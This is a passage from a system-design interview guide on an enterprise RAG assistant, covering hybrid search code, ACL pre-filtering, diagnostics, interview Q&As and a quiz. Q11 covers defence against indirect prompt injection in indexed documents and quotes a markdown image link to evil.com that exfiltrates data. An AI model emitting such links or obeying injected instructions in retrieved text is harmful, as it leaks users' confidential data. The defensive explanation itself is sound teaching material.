        for (int rank = 0; rank < vecRanked.Count; rank++)
        {
            int idx = vecRanked[rank].idx;
            rrf[idx] = rrf.GetValueOrDefault(idx) + 1.0 / (rrfK + rank + 1);
        }
        for (int rank = 0; rank < kwRanked.Count; rank++)
        {
            if (kwRanked[rank].score > 0)
            {
                int idx = kwRanked[rank].idx;
                rrf[idx] = rrf.GetValueOrDefault(idx) + 1.0 / (rrfK + rank + 1);
            }
        }

        return rrf
            .OrderByDescending(kv => kv.Value)
            .Take(topK)
            .Select(kv => new SearchResult(permitted[kv.Key], kv.Value))
            .ToList();
    }
}
```
````

---

## 12. Verification, Load Testing & CLI Diagnostics

```bash
# 1. Verify ACL pre-filtering in OpenSearch / Elasticsearch hybrid query
curl -s -X POST "https://search.internal:9200/rag_chunks_v3/_search" \
  -H "Content-Type: application/json" \
  -d '{
    "size": 10,
    "query": {
      "bool": {
        "filter": [{ "terms": { "acl_groups": ["grp_eng", "grp_all"] } }],
        "should": [
          { "match": { "text": "vacation policy PROJ-402" } },
          { "knn": { "embedding": { "vector": [0.012, -0.044], "k": 50 } } }
        ]
      }
    }
  }' | jq '.hits.total.value'

# 2. Measure SSE Time-To-First-Token (TTFT) and total stream time
curl -N -s -w "\nTTFT: %{time_starttransfer}s | Total: %{time_total}s\n" \
  -H "Authorization: Bearer $OIDC_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"query":"How many vacation days do engineers get?"}' \
  https://rag.internal/v1/ask

# 3. Check Kafka consumer lag on P0 ACL revocation topic (alert if lag > 100)
kafka-consumer-groups.sh --bootstrap-server kafka:9092 \
  --describe --group acl-sync-workers | awk 'NR>1 {print $1, $2, "LAG:", $6}'

# 4. Run offline RAG evaluation suite (Recall@5 + Faithfulness)
python -m eval.run_suite --dataset data/golden_500.jsonl --top-k 6 --min-recall 0.90
```

---

## 13. Common Interview Mistakes & Red Flags

1. **Filtering permissions in the system prompt:** Asking the LLM "only reveal this if the user is in HR" is a catastrophic security vulnerability vulnerable to trivial prompt injection.
2. **Post-filtering vector search results:** Fetching global top-50 vectors and dropping unauthorized ones causes zero-result answers for restricted users when popular global docs dominate.
3. **Vector-only search without BM25:** Fails on product SKUs, Jira IDs, error codes (`0x80040154`), and exact employee names.
4. **Ignoring ingestion/ACL freshness:** Treating ingestion as a one-time batch script instead of an incremental pipeline with a high-priority ACL revocation lane.
5. **Evaluating only the final answer:** Without separate $\text{Recall}@k$ metrics, teams waste weeks tuning prompts when the retriever never found the right passage.
6. **Stuffing 30 chunks into the context window:** Increases latency, skyrockets token cost, and triggers the "lost in the middle" degradation in LLM attention.
7. **ACL-blind semantic caching:** Returning a cached answer to User B that was synthesized from documents only User A could read.

---

## 14. Key Terminology & Glossary

| Term | Precise Definition |
| :--- | :--- |
| **Hybrid Search** | Combining dense vector similarity (semantic meaning) with sparse lexical search (BM25) to maximize recall. |
| **Reciprocal Rank Fusion (RRF)** | Score-agnostic rank aggregation formula $\sum \frac{1}{k + \text{rank}_i}$ that merges multiple ranked lists. |
| **Cross-Encoder Re-Ranker** | A transformer model that processes `(query, passage)` jointly with full cross-attention for high-precision scoring of top-50 candidates. |
| **ACL Pre-Filtering** | Applying user group permissions inside the search index before/during candidate retrieval so unauthorized text never leaves the index. |
| **RAG Triad** | Evaluation framework measuring Context Relevance, Groundedness (Faithfulness), and Answer Relevance independently. |
| **Time-to-First-Token (TTFT)** | Elapsed time from API request receipt until the first streamed answer token reaches the client. |
| **Scalar Quantization (`int8`)** | Compressing 32-bit floats to 8-bit integers to cut vector RAM usage by $4\times$ with minimal recall impact. |
| **Indirect Prompt Injection** | Adversarial instructions embedded inside indexed documents designed to hijack the LLM when retrieved. |
| **Abstention Threshold** | Minimum re-ranker score below which the assistant refuses to answer ("I don't know") rather than hallucinate. |
| **Semantic Cache** | Cache keyed by query embedding similarity + caller ACL hash to serve repeated questions without calling the LLM. |

---

## 15. Interview Follow-Up Questions (12 Q&As)

### Basic Conceptual Questions

<details>
<summary><strong>Q1: Why do we need both BM25 and vector search in enterprise RAG? [BASIC]</strong></summary>

Dense embeddings capture semantic paraphrases (e.g., "PTO" matches "annual leave"), while BM25 excels at exact lexical tokens like Jira ticket keys (`ENG-1042`), error codes, acronyms, and proper nouns. Combining them via RRF consistently outperforms either alone.

</details>

<details>
<summary><strong>Q2: What is the difference between a bi-encoder and a cross-encoder? [BASIC]</strong></summary>

A bi-encoder embeds queries and documents independently so document vectors can be pre-computed and indexed in HNSW for millisecond retrieval. A cross-encoder concatenates `(query, chunk)` and runs full self-attention across both; it is too slow for 50M chunks ($O(N)$), so we use it only to re-rank the top 50 candidates down to 6.

</details>

<details>
<summary><strong>Q3: How do you enforce document permissions without slowing down search? [BASIC]</strong></summary>

Store flattened `acl_groups` as an indexed keyword array on every chunk, cache `user_id -> groups` in Redis, and pass the caller's groups as a pre-filter bitmap inside the search query. Unauthorized chunks are excluded during index traversal and never reach the re-ranker or LLM.

</details>

<details>
<summary><strong>Q4: Why stream responses with SSE instead of waiting for the full LLM output? [BASIC]</strong></summary>

Generating 400 tokens takes 3–6 seconds. Streaming via Server-Sent Events (SSE) delivers the first token in under 1.5 seconds, dramatically improving perceived responsiveness while allowing final citation verification at the end of the stream.

</details>

### Scenario-Based Architecture Questions

<details>
<summary><strong>Q5: A user loses access to a confidential HR folder in Google Drive. How do you ensure they cannot query it 30 seconds later? [SCENARIO]</strong></summary>

Route IdP/Drive permission webhooks to a dedicated `P0-acl-events` Kafka topic separate from bulk document re-indexing. Workers update the `acl_groups` field on affected chunks (or update a fast document-level ACL sidecar) and publish a Redis invalidation for the user's group cache. Additionally, re-verify live permissions for cited `doc_id`s before returning citations.

</details>

<details>
<summary><strong>Q6: Your CFO says LLM API costs hit $400K/month. How do you cut costs by 60% without hurting quality? [SCENARIO]</strong></summary>

1) Deploy a semantic cache keyed by `(query_cluster, acl_hash)` to absorb ~30% of repeated HR/IT questions. 2) Route simple factual lookups to a smaller model (e.g., 8B/Haiku) and reserve frontier models for multi-doc synthesis. 3) Tighten re-ranking from 12 chunks to 5–6 high-precision chunks, cutting input tokens by 50%.

</details>

<details>
<summary><strong>Q7: Users report the assistant gives confident wrong answers about newly updated policies. How do you debug and fix? [SCENARIO]</strong></summary>

Inspect the `trace_id` in ClickHouse to separate retrieval failure from generation failure. If the old chunk was retrieved, check connector lag and implement `content_hash` deduplication + `updated_at` recency boosting in RRF. If the new chunk was retrieved but ignored, lower the LLM temperature, add explicit grounding instructions, and raise the re-ranker abstention threshold.

</details>

<details>
<summary><strong>Q8: How do you handle multi-page PDFs with complex financial tables? [SCENARIO]</strong></summary>

Naive fixed-token chunking splits table rows from column headers, destroying meaning. Use layout-aware PDF parsers (e.g., Unstructured / Docling) to extract tables as intact Markdown/HTML blocks, prepend the table caption and parent section heading, and store them as dedicated table chunks.

</details>

### Advanced & Tricky Interview Questions

<details>
<summary><strong>Q9: How do you prevent semantic caching from leaking data across users with different permissions? [TRICKY]</strong></summary>

Never key a semantic cache solely on the query embedding. Include a canonical hash of the user's sorted `acl_groups` in the cache key—or better, cache the *retrieved `chunk_ids` + generated answer* and verify that the current caller's `acl_groups` intersect with every cached `chunk_id`'s ACL before serving a cache hit.

</details>

<details>
<summary><strong>Q10: A user belongs to 800 nested Active Directory groups, causing search latency to spike 10x. How do you fix this? [TRICKY]</strong></summary>

Instead of passing 800 string group names in every search query, map groups to compact 32-bit integers and pre-compute Roaring Bitmaps per user or use a two-tier ACL model: expand small groups on the chunk, or evaluate a fast sidecar document-level ACL bitmask inside the search shard plugin.

</details>

<details>
<summary><strong>Q11: How do you defend against an employee hiding an indirect prompt injection inside a public Confluence page? [TRICKY]</strong></summary>

Wrap all retrieved passages in strict structural delimiters (e.g., `<untrusted_context>...</untrusted_context>`) and instruct the model to treat them purely as data. Strip hidden HTML/CSS text during ingestion, run a lightweight prompt-injection classifier on retrieved chunks, and enforce a DLP/output filter so the LLM cannot render external markdown image links (`![img](https://evil.com?leak=...)`) that exfiltrate data.

</details>

<details>
<summary><strong>Q12: How do you handle "multi-hop" questions where the answer requires connecting two separate documents? [TRICKY]</strong></summary>

Single-shot retrieval fails when Doc A mentions "Project Apollo" and Doc B defines "Project Apollo's budget." Use **query decomposition / iterative retrieval**: have a fast planner model rewrite the query into sub-queries, run parallel hybrid searches, or perform a second retrieval hop conditioned on entities extracted from the first hop's top chunks.

</details>

---

## 16. One-Page Master Cheat Sheet

> [!cheatsheet] Design a RAG Knowledge Assistant — Master Cheat Sheet
> ### 1. Golden Rule & Scale Math
> Enforce ACLs via **pre-filtering inside the retrieval index**, never in the prompt. 50M chunks $\approx$ 205 GB `float32` (~51 GB `int8`); 50 QPS $\times$ 4K tokens $\approx$ 2.9B input tokens/day.
>
> ### 2. Retrieval & Grounding Pipeline
> - **Chunking:** Structure-aware hierarchical chunking (400–600 tokens, 10% overlap, intact tables, `[Doc > Section]` breadcrumb prefix).
> - **Hybrid Retrieval:** BM25 (exact IDs/codes) + HNSW dense vectors (semantics) merged via **Reciprocal Rank Fusion (RRF, $k=60$)**, pre-filtered by `acl_groups` bitmap.
> - **Re-Ranking & Abstention:** Cross-Encoder re-ranks 50 $\rightarrow$ 6 passages; abstain ("I don't know") if max score $< 0.35$.
> - **Freshness & Caching:** Separate Kafka P0 (ACL revocations <60 s) from P1 (document updates <15 min); scope semantic cache by ACL hash / chunk ACL check.
> - **Evaluation:** Measure Retrieval (`Recall@k`, `MRR`) independently from Generation (`Faithfulness`, `Answer Relevance`).
>
> ### 3. Interview Checklist
> - [ ] Justify ACL pre-filtering (vs post-filtering recall collapse and prompt-filtering security bugs)
> - [ ] Explain why Hybrid Search (BM25 + Dense) + RRF outperforms vector-only search on enterprise IDs
> - [ ] Include Cross-Encoder re-ranking, relevance abstention (<0.35), and verifiable `[1]`, `[2]` citations
> - [ ] Separate P0 ACL revocation (<60 s) from P1 doc re-indexing and scope semantic caches by ACLs

| Stage | Users / Scale | Core Architecture | Breaking Point |
| :--- | :--- | :--- | :--- |
| **Stage 1** | 100 – 1K | Monolith API + `pgvector` + `tsvector` + 15m cron | DB CPU saturation at 5M chunks |
| **Stage 2** | 10K – 100K | Kafka ingestion + OpenSearch + Redis ACL + Cross-Encoder | Single index tail latency + 800-group ACLs |
| **Stage 3** | 1M – 10M+ | Tenant-sharded index + ACL bitmaps + Multi-region LLM GW | Cross-region consistency & cost governance |

---

## Interview questions

> [!interview]
> **Why must document ACLs be enforced via pre-filtering inside the search index rather than post-filtering or prompt instructions?**  
> Prompt-level filtering is a critical security bug—prompt injection can easily trick the LLM into revealing restricted passages already in its context window. Post-filtering (fetching top-50 globally then dropping unauthorized chunks) collapses recall when 49 of the top 50 chunks belong to restricted folders. **Pre-filtering** intersects the user's `acl_groups` bitmap during HNSW/BM25 search so only authorized chunks are ever retrieved.

> [!interview]
> **Why is Hybrid Search (BM25 + Dense Vectors) with Reciprocal Rank Fusion (RRF) mandatory for enterprise RAG?**  
> Dense embeddings excel at semantic paraphrasing ("PTO" $\leftrightarrow$ "annual leave") but struggle with exact identifiers like Jira tickets (`PROJ-4912`) or error codes (`ERR_CONNECTION_REFUSED`). BM25 nails exact lexical tokens. RRF combines their ranked lists using $\sum \frac{1}{60 + \text{rank}}$ with zero score-normalization tuning before passing top-50 candidates to a Cross-Encoder.

> [!interview]
> **How do you prevent a semantic cache from leaking confidential data across employees?**  
> Never key a semantic cache solely by query embedding. Either include a hash of the user's sorted `acl_groups` in the cache key (for common role profiles) or store the cited `chunk_ids` with the cached answer and verify the caller's live ACLs against those chunks before returning a cache hit.

---

## Quiz

Test your understanding with these 6 quick questions, or take the full [16-question RAG Knowledge Assistant Quiz](/practice/quizzes/sdp-rag-knowledge-assistant/).

<details>
<summary><strong>1. Why does fixed 500-token chunking degrade enterprise RAG accuracy, and what replaces it?</strong></summary>

Fixed-size splitting cuts through tables, code blocks, and headings mid-thought. Structure-aware hierarchical chunking splits on headings first, keeps tables intact, caps chunks at 400–600 tokens with 10% overlap, and prepends a `[Doc Title > Section]` breadcrumb.
</details>

<details>
<summary><strong>2. What is the role of the Cross-Encoder after Hybrid Retrieval + RRF?</strong></summary>

Bi-encoders score query and document independently for fast retrieval, whereas a Cross-Encoder attends jointly over `(query, chunk)` pairs for the top 50 candidates—picking the 6 most relevant passages and providing a calibrated cutoff (e.g., `< 0.35` triggers abstention).
</details>

<details>
<summary><strong>3. How do you meet a <60-second ACL revocation SLA when full document re-indexing takes up to 15 minutes?</strong></summary>

Route permission changes on a dedicated **P0 Kafka priority lane** and store group memberships in a fast **Redis ACL sidecar** + bitmap index update, decoupled from slow P1 PDF parsing and embedding jobs.
</details>

<details>
<summary><strong>4. How do you handle multi-hop questions where Doc A mentions "Project Apollo" and Doc B defines "Project Apollo's budget"?</strong></summary>

Use **query decomposition / iterative retrieval**: a fast planner rewrites the question into parallel sub-queries or executes a second retrieval hop conditioned on entities extracted from the first hop's chunks.
</details>

<details>
<summary><strong>5. Why should you evaluate Retrieval (`Recall@k`, `MRR`) separately from Generation (`Faithfulness`)?</strong></summary>

If the relevant chunk is missing from the top-6 retrieved passages, no amount of prompt engineering can produce a grounded answer; separating metrics isolates search/chunking bugs from LLM hallucination bugs.
</details>

<details>
<summary><strong>6. What makes Time-to-First-Token (TTFT) stay under 1.5 seconds p95?</strong></summary>

Run ACL group lookup and query embedding in parallel, execute hybrid search + Cross-Encoder re-ranking within ~200–350 ms, and stream LLM tokens immediately over Server-Sent Events (SSE).
</details>

---

## Further Reading

- Lewis et al., *Retrieval-Augmented Generation for Knowledge-Intensive NLP Tasks* (2020).
- OWASP Top 10 for LLM Applications (Prompt Injection, Sensitive Information Disclosure).
- Cormack, Clarke, & Buettcher, *Reciprocal Rank Fusion Outperforms Condorcet and Individual Rank Learning Methods* (SIGIR 2009).

---

## Next

Continue with [Design an Enterprise AI Agent Platform: Harness, Tools, MCP, Multi-Agent](../36-design-an-enterprise-ai-agent-platform/README.md).
